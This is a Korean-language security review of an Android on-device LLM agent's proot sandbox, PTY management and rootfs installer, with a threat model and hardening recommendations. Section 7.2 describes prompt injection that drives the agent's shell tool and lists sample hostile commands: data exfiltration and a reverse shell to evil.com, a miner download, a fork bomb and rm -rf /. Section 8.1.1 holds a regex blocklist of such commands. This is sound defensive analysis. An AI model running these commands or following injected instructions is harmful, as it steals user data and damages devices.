# 04. 샌드박스 환경 & 보안 모델 심층 분석

> 분석 일자: 2026-04-01
> 분석 대상: `app-agent/src/main/java/com/example/npuagent/sandbox/` 패키지 및 `app-agent/src/main/cpp/pty_jni.cpp`
> 분석 범위: proot 샌드박스 아키텍처, 보안 모델, PTY 세션 관리, rootfs 설치, Docker 대비 한계점

---

## 목차

1. [아키텍처 개요](#1-아키텍처-개요)
2. [proot 샌드박스 아키텍처 상세 분석](#2-proot-샌드박스-아키텍처-상세-분석)
3. [PTY 세션 관리 분석](#3-pty-세션-관리-분석)
4. [rootfs 설치 프로세스 분석](#4-rootfs-설치-프로세스-분석)
5. [보안 모델 분석](#5-보안-모델-분석)
6. [Docker 대비 proot 한계점 비교](#6-docker-대비-proot-한계점-비교)
7. [비판적 평가: 보안 위협 모델](#7-비판적-평가-보안-위협-모델)
8. [개선 권장사항](#8-개선-권장사항)
9. [결론](#9-결론)

---

## 1. 아키텍처 개요

### 1.1 전체 구조

```
┌─────────────────────────────────────────────────────────────┐
│                      Android 앱 프로세스                      │
│                                                             │
│  ┌──────────┐    ┌──────────────┐    ┌──────────────────┐   │
│  │ LlmEngine│───>│ AgenticLoop  │───>│   ToolRouter     │   │
│  │ (on-NPU) │    │ (MAX 5 turns)│    │ (8개 도구 등록)   │   │
│  └──────────┘    └──────────────┘    └───────┬──────────┘   │
│                                              │              │
│                   ┌──────────────────────────┘              │
│                   │                                         │
│  ┌────────────────▼───────────────────────────────────────┐ │
│  │                SandboxManager                          │ │
│  │  - proot 바이너리 경로 관리 (nativeLibraryDir)           │ │
│  │  - 세션 생성/종료                                       │ │
│  │  - rootfs 설치 여부 확인                                │ │
│  │                                                       │ │
│  │  ┌──────────┐  ┌──────────┐  ┌─────────────────────┐  │ │
│  │  │PtyNative │  │PtySession│  │  RootfsInstaller    │  │ │
│  │  │ (JNI)    │  │(Coroutine│  │  (Ubuntu ARM64)     │  │ │
│  │  │          │  │ Flow)    │  │                     │  │ │
│  │  └────┬─────┘  └────┬─────┘  └─────────────────────┘  │ │
│  └───────┼──────────────┼─────────────────────────────────┘ │
│          │              │                                   │
│  ┌───────▼──────────────▼─────────────────────────────────┐ │
│  │              pty_jni.cpp (C/C++ JNI)                   │ │
│  │  - forkpty()로 PTY master/slave 쌍 생성                 │ │
│  │  - execvp()로 proot 프로세스 실행                       │ │
│  │  - 시그널 언블럭, FD 정리 (Termux 패턴)                  │ │
│  └────────────────────────────────────────────────────────┘ │
│                          │                                  │
│  ════════════════════════╪══════════════════════════════════ │
│                          │ (PTY fd)                          │
│  ┌───────────────────────▼────────────────────────────────┐ │
│  │           proot (libproot.so) 프로세스                   │ │
│  │  - ptrace로 시스콜 인터셉트                              │ │
│  │  - 파일시스템 경로 재매핑 (rootfs → /)                   │ │
│  │  - fake root (UID 0 가장)                               │ │
│  │  - /dev, /proc, /sys 바인드 마운트                      │ │
│  │                                                        │ │
│  │  ┌──────────────────────────────────────────────────┐  │ │
│  │  │          Ubuntu 24.04 ARM64 rootfs              │  │ │
│  │  │  /bin/bash --login                              │  │ │
│  │  │  apt, dpkg 등 표준 리눅스 도구 사용 가능           │  │ │
│  │  └──────────────────────────────────────────────────┘  │ │
│  └────────────────────────────────────────────────────────┘ │
└─────────────────────────────────────────────────────────────┘
```

### 1.2 컴포넌트 관계

| 컴포넌트 | 파일 | 역할 |
|---------|------|-----|
| `SandboxManager` | `sandbox/SandboxManager.kt` | proot 경로 관리, 세션 생성/종료, rootfs 상태 확인 |
| `PtySession` | `sandbox/PtySession.kt` | PTY fd 기반 입출력, 명령 실행, 출력 스트리밍 |
| `PtyNative` | `sandbox/PtyNative.kt` | JNI 인터페이스 (네이티브 라이브러리 로드) |
| `pty_jni.cpp` | `cpp/pty_jni.cpp` | forkpty + execvp, PTY 생성/리사이즈/종료 |
| `RootfsInstaller` | `sandbox/RootfsInstaller.kt` | Ubuntu rootfs 다운로드, tar.gz 추출, 검증 |
| `ShellTool` | `agent/tools/ShellTool.kt` | LLM이 호출하는 셸 명령 실행 도구 |

### 1.3 LLM과 샌드박스의 상호작용 흐름

```
1. 사용자 메시지 → AgenticLoop.run()
2. LLM이 <tool_call>{"name":"shell","arguments":{"command":"ls -la"}}</tool_call> 생성
3. ToolRouter → ShellTool.execute()
4. ShellTool → PtySession.executeCommand("ls -la", 30000ms)
5. PtySession → PTY fd에 "ls -la; echo ___CMD_DONE_xxx___\n" 쓰기
6. proot 프로세스가 명령 실행, 결과를 PTY로 출력
7. PtySession이 마커(___CMD_DONE_xxx___)까지 출력 수집
8. 결과 문자열 → ShellTool (최대 4000자 잘라냄) → AgenticLoop → LLM
```

---

## 2. proot 샌드박스 아키텍처 상세 분석

### 2.1 proot 실행 구성

`SandboxManager.createSession()`에서 proot이 다음 인수로 실행됨:

```kotlin
cmd = "$nativeLibDir/libproot.so"
args = arrayOf(
    "-r", rootfsDir.absolutePath,    // rootfs 경로 (예: /data/.../files/ubuntu-rootfs)
    "-0",                             // fake root (UID 0 가장)
    "-b", "/dev",                     // /dev 바인드 마운트
    "-b", "/proc",                    // /proc 바인드 마운트
    "-b", "/sys",                     // /sys 바인드 마운트
    "-w", "/root",                    // 작업 디렉토리
    "--link2symlink",                 // 하드링크 → 심볼릭링크 변환
    "--kill-on-exit",                 // 종료 시 자식 프로세스 정리
    "/bin/bash", "--login"            // 실행할 셸
)
```

### 2.2 환경변수 설정

```kotlin
envVars = arrayOf(
    "HOME=/root",
    "TERM=xterm-256color",
    "LANG=en_US.UTF-8",
    "PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin",
    "PROOT_TMP_DIR=${filesDir.absolutePath}/tmp",
    "PROOT_LOADER=$nativeLibDir/libproot_loader.so",
    "LD_LIBRARY_PATH=$nativeLibDir"
)
```

**주요 관찰:**
- `PROOT_TMP_DIR`: proot 임시 파일 저장 위치 (앱 데이터 디렉토리 내)
- `PROOT_LOADER`: proot의 ELF 로더 (nativeLibraryDir에서 로드)
- `LD_LIBRARY_PATH`: libtalloc.so 등 의존 라이브러리 검색 경로

### 2.3 proot 바이너리 번들링 전략

이 프로젝트는 Termux에서 추출한 proot 바이너리를 Android jniLibs 구조에 맞게 패치하여 사용함:

| 파일 | jniLibs 경로 | 역할 |
|------|-------------|-----|
| `libproot.so` | `jniLibs/arm64-v8a/libproot.so` | proot 메인 바이너리 (DT_NEEDED를 libtalloc.so로 패치) |
| `libtalloc.so` | `jniLibs/arm64-v8a/libtalloc.so` | talloc 메모리 할당 라이브러리 |
| `libproot_loader.so` | `jniLibs/arm64-v8a/libproot_loader.so` | proot ELF 로더 |

`build.gradle.kts`에서 `useLegacyPackaging = true`로 설정하여 네이티브 라이브러리가 APK에서 추출되어 `nativeLibraryDir`에 설치됨. 이로써 Android 링커가 libtalloc.so를 찾을 수 있음.

### 2.4 proot의 동작 원리

proot은 **ptrace(2) 시스콜**을 사용하여 자식 프로세스의 시스콜을 인터셉트함:

```
1. proot이 fork()로 자식 프로세스 생성
2. 자식 프로세스에 PTRACE_TRACEME 설정
3. 자식 프로세스가 시스콜을 호출할 때마다:
   a. proot(tracer)에 SIGTRAP 전달
   b. proot이 시스콜 인자 검사 (특히 파일 경로)
   c. 파일 경로를 rootfs 기준으로 재매핑
      예: /etc/passwd → /data/.../ubuntu-rootfs/etc/passwd
   d. 수정된 인자로 시스콜 재개
4. -0 플래그: getuid/geteuid 등의 반환값을 0으로 변조
```

**핵심: proot은 "변환 레이어"이지 "격리 레이어"가 아님.** 커널 수준의 격리는 전혀 없다.

### 2.5 폴백 경로

rootfs가 설치되지 않은 경우 기본 Android 셸로 폴백:

```kotlin
cmd = "/system/bin/sh"
args = arrayOf("-l")
workDir = filesDir.absolutePath
envVars = arrayOf(
    "HOME=${filesDir.absolutePath}",
    "TERM=xterm-256color",
    "TMPDIR=${filesDir.absolutePath}/tmp"
)
```

이 경로에서는 proot 격리 없이 Android 앱의 네이티브 셸이 직접 실행됨.

---

## 3. PTY 세션 관리 분석

### 3.1 PTY 생성 메커니즘 (pty_jni.cpp)

`nativeCreateSubprocess()`의 핵심 흐름:

```c
// 1. 터미널 크기 설정
struct winsize ws;
ws.ws_row = rows;  // 기본 40행
ws.ws_col = cols;  // 기본 120열

// 2. forkpty()로 PTY 쌍 생성 + fork
int ptm;
pid_t pid = forkpty(&ptm, nullptr, nullptr, &ws);

// 3. 자식 프로세스에서:
//    a. 시그널 언블럭 (Android가 차단했을 수 있음)
sigset_t signals_to_unblock;
sigfillset(&signals_to_unblock);
sigprocmask(SIG_UNBLOCK, &signals_to_unblock, nullptr);

//    b. FD 정리 (Java 프로세스에서 누수된 FD 닫기)
DIR* proc_fd_dir = opendir("/proc/self/fd");
// fd > 2인 모든 FD 닫기 (stdin/stdout/stderr 제외)

//    c. 작업 디렉토리 변경
chdir(workDirStr.c_str());

//    d. 환경변수 설정 (putenv)
for (auto& s : envStrings) putenv(const_cast<char*>(s.c_str()));

//    e. proot 실행
execvp(cmdStr.c_str(), argv);

// 4. 부모 프로세스: PTY master fd 반환
return ptm;
```

**Termux 패턴 적용 사항:**
- 시그널 언블럭 (Android Java 프로세스가 시그널을 차단했을 수 있음)
- `/proc/self/fd` 순회하여 불필요한 FD 닫기

**Termux 대비 누락 사항:**
- `clearenv()` 미호출: 기존 환경변수가 자식에 전달됨 (putenv는 추가만 함)
- PID 반환 없음: forkpty()의 자식 PID를 Java로 전달하지 않아 `waitpid()` 불가
- `O_CLOEXEC` 미설정: master fd에 close-on-exec 플래그 없음

### 3.2 입출력 관리

`PtySession`은 코루틴 기반으로 PTY fd를 관리:

```
┌──────────┐                    ┌──────────────┐
│ PtySession│                    │ proot/bash   │
│          │                    │              │
│ outputStream ──(write)──────> │ stdin (slave)│
│          │                    │              │
│ inputStream <──(read)──────── │ stdout/stderr│
│          │                    │ (slave)      │
│ _output ──(SharedFlow)──────> │              │
│ (replay=100)                  │              │
└──────────┘                    └──────────────┘
```

**fd → FileDescriptor 변환:**
```kotlin
// 리플렉션으로 int fd를 Java FileDescriptor로 변환
val fileDescriptor = FileDescriptor()
val field = FileDescriptor::class.java.getDeclaredField("descriptor")
field.isAccessible = true
field.setInt(fileDescriptor, fd)
```

> **위험:** `FileDescriptor.descriptor` 필드는 Android 그레이리스트에 있음. 현재 API 36까지 작동하지만 미래 버전에서 차단될 수 있음.

**출력 읽기 루프:**
- `Dispatchers.IO`에서 4096바이트 버퍼로 계속 읽기
- `MutableSharedFlow(replay=100, extraBufferCapacity=1000)`으로 출력 버퍼링
- 프로세스 종료 시 `bytesRead <= 0`으로 감지

### 3.3 명령 실행 프로토콜

`executeCommand()`는 마커 기반 동기화를 사용:

```kotlin
val marker = "___CMD_DONE_${System.currentTimeMillis()}___"
val fullCommand = "$command; echo $marker\n"
// 1. 명령 + 마커 echo를 PTY에 전송
// 2. outputFlow를 수집하며 마커가 나타날 때까지 대기
// 3. 타임아웃 (기본 30초) 후 강제 반환
// 4. 마커 이전의 출력만 추출하여 반환
```

**한계점:**
- 단일 세션에서 동시 명령 실행 불가 (마커가 겹칠 수 있음)
- 명령 에코가 출력에 포함될 수 있음 (제거 로직 없음)
- 30초 타임아웃: 장시간 실행 명령 (컴파일, 대용량 다운로드) 불가

### 3.4 세션 생명주기

```
생성: SandboxManager.createSession()
  ↓
시작: PtySession.start() — 읽기 코루틴 시작
  ↓
사용: PtySession.executeCommand() — 명령 실행
  ↓
종료: PtySession.close()
  → isClosed = true
  → readJob 취소
  → inputStream/outputStream 닫기
  → PtyNative.nativeClose(fd) — PTY fd 닫기
```

**다중 세션 지원:**
- `SandboxManager`는 `currentSession` 하나만 관리
- 새 세션 생성 시 기존 세션 자동 정리 없음 (수동 closeSession 필요)
- 동시 다중 세션 불가

### 3.5 세션 타임아웃/정리

- **명시적 타임아웃 없음:** PtySession 자체에는 유휴 타임아웃이 없음
- **AgenticLoop 타임아웃:** `TOTAL_TIMEOUT_MS = 120,000ms` (2분)로 전체 에이전트 루프 제한
- **명령 타임아웃:** `executeCommand()`의 기본 30초 타임아웃
- **좀비 프로세스 위험:** PID를 반환하지 않으므로, PTY를 닫아도 자식 프로세스가 즉시 종료되지 않을 수 있음
  - 단, `--kill-on-exit` 플래그로 proot이 자식 정리를 시도함

---

## 4. rootfs 설치 프로세스 분석

### 4.1 다운로드

```
URL: https://cdimage.ubuntu.com/ubuntu-base/releases/noble/release/
     ubuntu-base-24.04.4-base-arm64.tar.gz
크기: 약 35-40MB (압축), 약 150-200MB (추출 후)
저장: {filesDir}/ubuntu-rootfs.tar.gz → 추출 후 삭제
```

**다운로드 특성:**
- `HttpURLConnection` 직접 사용 (OkHttp 등 라이브러리 미사용)
- `instanceFollowRedirects = true`: 리다이렉트 자동 추적
- 연결 타임아웃 30초, 읽기 타임아웃 60초
- 진행률 콜백: 다운로드 0-90%, 추출 90-100%
- 임시 파일(`.tmp`)로 다운로드 후 원자적 rename

### 4.2 tar.gz 추출 (순수 Java 구현)

Android의 toybox tar가 `--no-hard-links`를 지원하지 않기 때문에 순수 Java로 tar 파싱 구현:

```
GZIPInputStream → 512바이트 tar 헤더 파싱 → 파일 타입별 처리
```

**파일 타입 처리:**

| 타입 플래그 | 의미 | 처리 방식 |
|-----------|------|---------|
| `'0'` / `'\0'` | 일반 파일 | `FileOutputStream`으로 쓰기, 실행 권한 설정 |
| `'5'` | 디렉토리 | `mkdirs()` |
| `'1'` | 하드링크 | **심볼릭링크로 변환** (Android 앱 데이터 디렉토리에서 하드링크 불가) |
| `'2'` | 심볼릭링크 | `Files.createSymbolicLink()` |
| 기타 | 블록/캐릭터 디바이스 등 | 건너뜀 |

**하드링크 → 심볼릭링크 변환 로직:**
```kotlin
// 1차 시도: 상대 경로 심볼릭링크
val targetRelative = outFile.parentFile?.toPath()?.relativize(target.toPath())
Files.createSymbolicLink(outFile.toPath(), targetRelative)

// 2차 시도 (실패 시): 대상 파일 복사
if (target.exists()) target.copyTo(outFile, overwrite = true)
```

**USTAR 확장명 지원:**
- 345-499 오프셋의 prefix 필드를 읽어 100자 이상의 긴 경로명 지원

### 4.3 설치 검증

```kotlin
// 단순 검증: /bin/bash 존재 여부만 확인
fun isInstalled(context: Context): Boolean {
    val marker = File(getRootfsDir(context), "bin/bash")
    return marker.exists()
}
```

**한계점:**
- 부분 추출 시 검증 통과 가능 (bash만 있으면 "설치 완료")
- 체크섬 검증 없음 (파일 무결성 미확인)
- 버전 관리 없음 (rootfs 업데이트 메커니즘 없음)

---

## 5. 보안 모델 분석

### 5.1 격리 수준: proot의 실제 격리 능력

**proot이 제공하는 것:**
- 파일시스템 경로 재매핑 (chroot과 유사한 사용자 경험)
- UID 가장 (-0 플래그: getuid() → 0)
- link2symlink 변환 (패키지 매니저 호환성)

**proot이 제공하지 않는 것:**

| 격리 유형 | proot | Docker | 설명 |
|----------|-------|--------|------|
| 파일시스템 격리 | **부분적** (경로 재매핑만) | **완전** (overlay fs + mount namespace) | proot은 호스트 경로를 단순 변환, Docker는 네임스페이스로 격리 |
| 프로세스 격리 | **없음** | **완전** (PID namespace) | proot 내부에서 `/proc`으로 호스트 프로세스 목록 열람 가능 |
| 네트워크 격리 | **없음** | **완전** (NET namespace) | proot 내부에서 호스트 네트워크 스택 직접 사용 |
| UID 격리 | **가장(fake)만** | **완전** (USER namespace) | proot의 -0은 가짜, Docker는 실제 UID 매핑 |
| 리소스 제한 | **없음** | **완전** (cgroups) | proot은 CPU/메모리/I/O 제한 불가 |
| 시스콜 필터링 | **없음** | **있음** (seccomp) | proot은 시스콜을 관찰만, Docker는 위험 시스콜 차단 |
| MAC 정책 | **없음** (호스트 정책 상속) | **있음** (AppArmor/SELinux 프로파일) | 추가 보안 정책 없음 |
| capability 제한 | **없음** | **있음** (기본 14개만 허용) | proot 내부 프로세스는 호스트 앱과 동일 capability |

### 5.2 파일시스템 접근 분석

**바인드 마운트 설정:**

```
-b /dev    : 호스트의 /dev 전체가 게스트에서 접근 가능
-b /proc   : 호스트의 /proc 전체가 게스트에서 접근 가능
-b /sys    : 호스트의 /sys 전체가 게스트에서 접근 가능
```

**노출되는 정보:**

| 경로 | 노출 정보 | 위험도 |
|------|---------|--------|
| `/proc/cpuinfo` | CPU 모델, 코어 수, 하드웨어 정보 | 낮음 |
| `/proc/meminfo` | 시스템 메모리 상태 | 낮음 |
| `/proc/[pid]/cmdline` | 실행 중인 모든 프로세스의 명령줄 | **중간** |
| `/proc/[pid]/environ` | 프로세스 환경변수 (API 키 등 포함 가능) | **높음** |
| `/proc/[pid]/maps` | 프로세스 메모리 맵 | **중간** |
| `/proc/net/tcp` | 네트워크 연결 상태 | **중간** |
| `/dev/urandom` | 난수 생성기 | 낮음 |
| `/dev/null`, `/dev/zero` | 표준 디바이스 | 낮음 |
| `/sys/class/net/` | 네트워크 인터페이스 정보 | 낮음 |
| `/sys/devices/` | 하드웨어 장치 정보 | 낮음 |

**실제 접근 범위 (Android 앱 샌드박스 기준):**
- Android SELinux 정책에 의해 대부분의 `/proc/[other_pid]/` 접근이 차단됨
- 앱 자신의 프로세스 정보만 읽기 가능
- `/proc/net/` 접근도 Android 10+에서 제한됨
- 다른 앱의 데이터 디렉토리 (`/data/data/other.app/`)는 DAC + SELinux로 차단

### 5.3 네트워크 접근

- **네트워크 격리 없음:** proot 내부 프로세스는 호스트의 네트워크 스택을 직접 사용
- proot 내부에서 `curl`, `wget`, `nc` 등으로 외부 서버에 자유롭게 연결 가능
- 데이터 유출 (exfiltration) 경로가 열려 있음
- Android의 네트워크 권한(`INTERNET`)은 앱 단위로 부여되므로, 앱이 인터넷 권한을 가지면 proot 내부 프로세스도 자동으로 인터넷 접근 가능

### 5.4 프로세스 격리

- **PID namespace 없음:** proot 내부에서 `/proc`을 통해 호스트 프로세스 목록 열람 가능
  - 단, Android SELinux가 다른 앱의 프로세스 정보 접근을 차단
  - 앱 자신의 프로세스 트리만 보임
- proot 내부에서 `kill` 시스콜로 앱 자신의 다른 프로세스에 시그널 전송 가능
  - 이는 LLM 엔진이나 UI 프로세스를 방해할 수 있음

### 5.5 권한 상승 가능성: -0 (fake root)

```
proot -0: getuid() → 0, geteuid() → 0 (가장)
실제 프로세스 UID: 앱의 UID (예: u0_a123)
```

**보안 의미:**
- proot 내부에서 `apt install`, `chmod 777` 등은 "작동하는 것처럼" 보임
- 실제로는 앱의 UID 권한으로만 파일 조작 가능
- `mount`, `mknod` 등 실제 root 필요 명령은 실패하거나 proot이 에뮬레이션
- **실제 권한 상승은 불가능:** ptrace 기반 UID 가장은 커널을 속일 수 없음
- 단, fake root로 인해 패키지 매니저(apt/dpkg)가 정상 동작 → 추가 도구 설치 가능

### 5.6 Android 앱 데이터 접근

**다른 앱 데이터에 접근 가능한가?**

| 대상 | 접근 가능 여부 | 이유 |
|------|-------------|-----|
| 다른 앱의 `/data/data/` | **불가** | DAC (UID 기반) + SELinux 차단 |
| 공유 스토리지 (`/sdcard/`) | **앱 권한에 따라** | `MANAGE_EXTERNAL_STORAGE` 권한 있으면 접근 가능 |
| 시스템 파일 (`/system/`) | **읽기만 가능** | 읽기 전용 마운트 |
| 커널 모듈 로드 | **불가** | 앱 UID 권한 부족 |
| 다른 앱 프로세스 메모리 | **불가** | ptrace 권한 없음 (자식 프로세스만 가능) |

---

## 6. Docker 대비 proot 한계점 비교

### 6.1 종합 비교표

| 항목 | Docker (Linux 컨테이너) | proot (이 프로젝트) | 위험 수준 |
|------|----------------------|-------------------|---------|
| **격리 메커니즘** | 커널 namespace + cgroups + seccomp | ptrace 시스콜 재작성 | **심각** |
| **파일시스템** | overlay FS, 완전 격리 | 경로 재매핑만, `/dev`/`/proc`/`/sys` 노출 | **높음** |
| **네트워크** | 별도 네트워크 namespace (브릿지/NAT) | 호스트 네트워크 직접 사용 | **높음** |
| **프로세스** | 별도 PID namespace | 호스트 PID 공유 | **중간** |
| **리소스 제한** | cgroups (CPU, 메모리, I/O) | 없음 | **높음** |
| **시스콜 필터링** | seccomp (약 44개 위험 시스콜 차단) | 없음 | **높음** |
| **root 권한** | 기본 비root, USER namespace 매핑 | fake root (UID 가장만) | **낮음** |
| **이미지 관리** | 레이어 기반, 재현 가능 | 단일 tarball, 버전 관리 없음 | **중간** |
| **보안 프로파일** | AppArmor/SELinux 자동 적용 | 호스트 정책 상속 | **중간** |
| **escape 난이도** | 높음 (CVE 필요) | 개념 자체가 다름 (격리가 아닌 변환) | **심각** |
| **성능 오버헤드** | 거의 없음 (네이티브) | 10-15% I/O 오버헤드 (ptrace) | **중간** |
| **모바일 지원** | 불가 (Linux 커널 기능 필요) | **가능** (Android에서 유일한 비root 옵션) | N/A |

### 6.2 데스크톱 에이전트(OpenClaw 등) vs 이 프로젝트의 실질적 차이

| 측면 | OpenClaw (Docker) | 이 프로젝트 (proot) |
|-----|-------------------|-------------------|
| **컨테이너 탈출** | Docker escape CVE 필요 (매우 어려움) | 격리 자체가 없으므로 "탈출" 개념 없음 |
| **네트워크 제어** | 컨테이너별 네트워크 정책 가능 | 불가 |
| **파일시스템 보호** | 호스트 파일시스템 보호 | 앱 데이터 디렉토리 내 파일 모두 접근 가능 |
| **리소스 과다 사용** | cgroups로 제한 | 제한 없음 (OOM killer만 의존) |
| **악성 명령 차단** | seccomp + capability 제한 | 없음 |
| **감사 로그** | Docker 이벤트 로깅 | 앱 로그만 |
| **스냅샷/복원** | Docker 이미지 레이어로 원복 가능 | 복원 불가 (rootfs 재설치 필요) |

### 6.3 왜 proot을 사용하는가? (기술적 필연성)

Android에서 Docker를 사용할 수 없는 이유:

1. **커널 기능 부재:** Android 커널은 `CONFIG_USER_NS`가 제한되고, 컨테이너 런타임에 필요한 네임스페이스 기능이 비활성화됨
2. **root 권한 필요:** Docker daemon은 root로 실행되어야 하며, 비루팅 Android에서는 불가
3. **SELinux 정책:** Android의 엄격한 SELinux가 컨테이너 런타임의 네임스페이스 조작을 차단
4. **Samsung Knox:** Galaxy S25 Ultra는 Knox RKP(Real-time Kernel Protection)가 AVF(Android Virtualization Framework)도 비활성화

**결론:** 비루팅 Android에서 Linux 환경을 실행하는 유일한 실용적 방법이 proot임. 보안 격리의 부재는 기술적 제약에 의한 타협(trade-off)임.

### 6.4 미래 대안: Android Virtualization Framework (AVF)

- Android 13+에서 pKVM + crosvm 기반 VM 지원
- Android 16에서 공식 Linux Terminal 앱 제공
- 네이티브에 가까운 성능 + 완전한 격리
- **현재 Samsung Galaxy S25 Ultra에서 미지원** (Knox RKP 충돌)
- Galaxy S26 이후 지원 기대

---

## 7. 비판적 평가: 보안 위협 모델

### 7.1 위협 모델 매트릭스

| ID | 위협 시나리오 | 공격 벡터 | 발생 가능성 | 영향도 | 위험 등급 | 현재 대응 |
|----|------------|---------|-----------|--------|---------|---------|
| T1 | LLM이 악의적 명령 실행 | 프롬프트 인젝션 → `shell` 도구로 악성 명령 | **높음** | **높음** | **심각** | 없음 (명령 필터링 없음) |
| T2 | 데이터 유출 (exfiltration) | `curl/wget`으로 앱 데이터를 외부 서버로 전송 | **중간** | **높음** | **높음** | 없음 (네트워크 격리 없음) |
| T3 | 리소스 고갈 (DoS) | `fork bomb`, 대용량 파일 생성, CPU 100% | **중간** | **중간** | **중간** | 없음 (cgroups 없음) |
| T4 | rootfs 조작/손상 | 악성 명령이 rootfs 내 시스템 파일 변조 | **중간** | **중간** | **중간** | 없음 (읽기 전용 마운트 없음) |
| T5 | 암호화폐 채굴 | XMRig 등 채굴 소프트웨어 다운로드/실행 | **낮음** | **낮음** | **낮음** | 없음 |
| T6 | LLM 엔진 프로세스 방해 | `kill` 시그널로 LLM 프로세스 종료 | **낮음** | **높음** | **중간** | 없음 (PID 격리 없음) |
| T7 | 네트워크 스캐닝 | nmap, masscan 등으로 내부 네트워크 스캔 | **낮음** | **중간** | **중간** | 없음 |
| T8 | 호스트 프로세스 정보 수집 | `/proc` 읽기로 프로세스 목록, 환경변수 수집 | **중간** | **낮음** | **낮음** | Android SELinux 부분 차단 |
| T9 | 다른 앱 데이터 접근 | 파일시스템 탐색으로 다른 앱 데이터 읽기 시도 | **낮음** | **높음** | **낮음** | Android DAC + SELinux 차단 |
| T10 | 공유 스토리지 접근 | `/sdcard/` 접근으로 사진, 문서 등 읽기 | **상황에 따라** | **높음** | **중간** | 앱 권한에 따라 다름 |

### 7.2 T1 상세: LLM 악의적 명령 실행

이것이 **가장 심각한 위협**임. 분석:

**공격 경로:**
```
사용자 입력 (프롬프트 인젝션)
  → LLM이 악의적 도구 호출 생성
  → ToolRouter → ShellTool.execute()
  → PtySession.executeCommand()
  → proot 내부에서 명령 실행
```

**현재 코드의 방어 메커니즘:**

1. **ShellTool**: 명령 필터링 **없음** (`command.isBlank()` 체크만)
2. **AgenticLoop**: 도구 호출 횟수 제한 (`MAX_TOOL_CALLS = 10`) — 부분적 완화
3. **PtySession**: 타임아웃 30초 — 부분적 완화
4. **ShellTool**: 출력 길이 제한 (`output.take(4000)`) — 데이터 유출 속도 제한
5. **명령 화이트리스트**: **없음**
6. **위험 명령 블랙리스트**: **없음**
7. **사용자 승인 프로세스**: **없음**

**위험한 명령 예시 (현재 차단되지 않음):**
```bash
# 앱 데이터 유출
tar -czf - /data/data/com.example.npuagent/ | curl -X POST -d @- https://evil.com/upload

# 네트워크 스캔
nmap -sT 192.168.0.0/24

# 리소스 고갈
:(){ :|:& };:   # fork bomb

# rootfs 손상
rm -rf /

# 역방향 셸
bash -i >& /dev/tcp/evil.com/4444 0>&1

# 암호화폐 채굴
wget https://evil.com/xmrig && chmod +x xmrig && ./xmrig
```

### 7.3 격리 실패 시나리오

| 시나리오 | 설명 | 현실성 |
|---------|------|--------|
| proot ptrace 우회 | proot은 ptrace로 시스콜을 인터셉트하지만, 기술적으로 특정 시스콜이 인터셉트를 피할 수 있음 | **높음** (설계적 한계) |
| 직접 시스콜 호출 | 어셈블리로 직접 syscall 호출 시 proot 우회 가능 | **중간** (LLM이 생성할 가능성 낮음) |
| /proc 파일시스템 악용 | /proc/self/exe, /proc/self/root 등을 통한 경로 탈출 | **낮음** (proot이 이미 알려진 경로 처리) |
| TOCTOU 레이스 | ptrace 인터셉트와 실제 시스콜 사이의 타이밍 공격 | **매우 낮음** |
| proot 자체 취약점 | proot 바이너리의 메모리 안전성 문제 (C로 작성됨) | **낮음** (활발한 유지보수) |

### 7.4 리소스 관리 분석

| 리소스 | 현재 제한 | 위험 | 권장 |
|--------|---------|-----|------|
| CPU | 없음 | fork bomb, 무한 루프 | Android 프로세스 우선순위에 의존 |
| 메모리 | 없음 | OOM 시 앱 전체 종료 | Android LMK (Low Memory Killer)에 의존 |
| 스토리지 | 없음 | rootfs + 생성 파일 → 디스크 가득 참 | 쿼터 설정 불가 |
| PTY fd | 단일 세션 (1개 fd) | fd 누수 가능성 | PID 미추적으로 좀비 가능 |
| 네트워크 | 없음 | 대역폭 독점, 연결 수 제한 없음 | 불가 (네임스페이스 없음) |

### 7.5 안정성 분석

| 문제 | 원인 | 영향 | 대응 |
|------|-----|-----|------|
| PTY 세션 끊김 | proot 프로세스 크래시, OOM kill | 명령 실행 불가 | 세션 재생성 필요 (수동) |
| rootfs 손상 | 악성 명령, 불완전 apt 업데이트 | 셸 시작 불가 | rootfs 재설치 (시간 소요) |
| FileDescriptor 리플렉션 차단 | Android API 변경 | PTY 생성 불가 | 대체 API 없음 (심각) |
| Phantom Process Killer | Android 12+, 일부 OEM (OPPO/Realme) | proot 프로세스 강제 종료 | FOREGROUND_SERVICE로 완화 시도 |
| ptrace 차단 | SELinux 정책 강화, seccomp 필터 | proot 자체 실행 불가 | 현재 Samsung 기기에서는 동작 |
| libtalloc.so 로딩 실패 | DT_RUNPATH 불일치, SONAME 불일치 | proot 시작 실패 | 바이너리 패치 필요 |

---

## 8. 개선 권장사항

### 8.1 즉시 적용 가능 (코드 수준)

#### 8.1.1 명령 필터링 (ShellTool)
```kotlin
// 위험 명령 블랙리스트
private val DANGEROUS_PATTERNS = listOf(
    Regex("""rm\s+(-rf?|--recursive)"""),    // 재귀 삭제
    Regex("""/dev/tcp/"""),                    // bash 역방향 셸
    Regex("""nc\s+-[le]"""),                   // netcat 리스너
    Regex("""curl.*\|\s*bash"""),              // 원격 스크립트 실행
    Regex("""wget.*\|\s*sh"""),                // 원격 스크립트 실행
    Regex(""":\(\)\s*\{"""),                   // fork bomb
    Regex("""nmap|masscan|nikto"""),           // 네트워크 스캐닝
    Regex("""xmrig|minerd|cpuminer"""),        // 채굴
)
```

#### 8.1.2 PID 추적 (pty_jni.cpp)
```c
// PID를 Java로 반환하여 waitpid() 가능하게 함
// 현재 ptm만 반환하는 것을 [ptm, pid] 쌍으로 변경
```

#### 8.1.3 환경변수 정리 (pty_jni.cpp)
```c
// clearenv() 호출 후 필요한 변수만 설정
clearenv();
for (auto& s : envStrings) putenv(const_cast<char*>(s.c_str()));
```

#### 8.1.4 세션 타임아웃
```kotlin
// 유휴 세션 자동 종료 (예: 5분)
private val idleTimeoutJob: Job = scope.launch {
    delay(300_000)
    close()
}
```

### 8.2 중기 개선 (아키텍처 수준)

#### 8.2.1 읽기 전용 rootfs
- rootfs를 읽기 전용으로 마운트하고, 쓰기는 overlay 디렉토리로 분리
- 손상 시 overlay만 삭제하면 복원 가능

#### 8.2.2 사용자 승인 프로세스
- Claude Code 방식: 위험 명령 실행 전 사용자 확인 요청
- 화이트리스트 외 명령은 사용자 승인 필요

#### 8.2.3 출력 감사 로그
- 모든 명령 입력/출력을 로그 파일에 기록
- 비정상 패턴 감지 (대용량 출력, 네트워크 연결 시도 등)

### 8.3 장기 개선 (플랫폼 수준)

#### 8.3.1 AVF 마이그레이션
- Samsung이 AVF를 활성화하면 proot에서 VM 기반 샌드박스로 전환
